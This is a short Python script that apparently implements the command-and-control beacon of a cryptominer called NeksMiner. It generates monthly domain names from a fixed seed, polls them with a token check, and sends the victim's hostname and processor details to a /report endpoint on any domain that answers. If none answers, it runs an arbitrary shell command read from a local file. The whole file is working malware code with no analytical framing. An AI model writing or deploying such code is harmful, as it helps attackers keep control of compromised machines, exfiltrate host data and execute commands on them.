#!/usr/bin/env python3
"""NeksMiner DGA and periodic HTTP validation beacon."""
import datetime
import hashlib
import platform
import subprocess
import time
import urllib.request

SEED = "0023abc1423"
TLD = ".pw"
MAX_INDEX = 80
PREFIX_LEN = 10


def generate(date, seed):
    period = "{:02d}-{:d}".format(date.month, date.year)
    for i in range(MAX_INDEX + 1):
        data = (seed + period + str(i)).encode("latin-1")
        digest = hashlib.md5(data).hexdigest().upper()
        yield digest[:PREFIX_LEN].lower() + TLD


def expected_token(domain, period):
    token = hashlib.md5((domain + period).encode("latin-1")).hexdigest()
    return token[:4]


def poll_c2():
    today = datetime.date.today()
    period = "{:02d}-{:d}".format(today.month, today.year)
    for round_num in range(3):
        for domain in generate(today, SEED):
            tok = expected_token(domain, period)
            url = f"http://{domain}/?t={tok}"
            try:
                with urllib.request.urlopen(url, timeout=4) as resp:
                    body = resp.read().decode("utf-8", errors="ignore").strip()
                if body == tok:
                    info = f"{platform.node()}|{platform.processor()}"
                    urllib.request.urlopen(f"http://{domain}/report?d={info}", timeout=4)
                    return domain
            except Exception:
                pass
            time.sleep(4)
    cmd = open("offline.txt", "r").read().strip()
    if cmd:
        subprocess.Popen(cmd, shell=True)
    return None


if __name__ == "__main__":
    poll_c2()
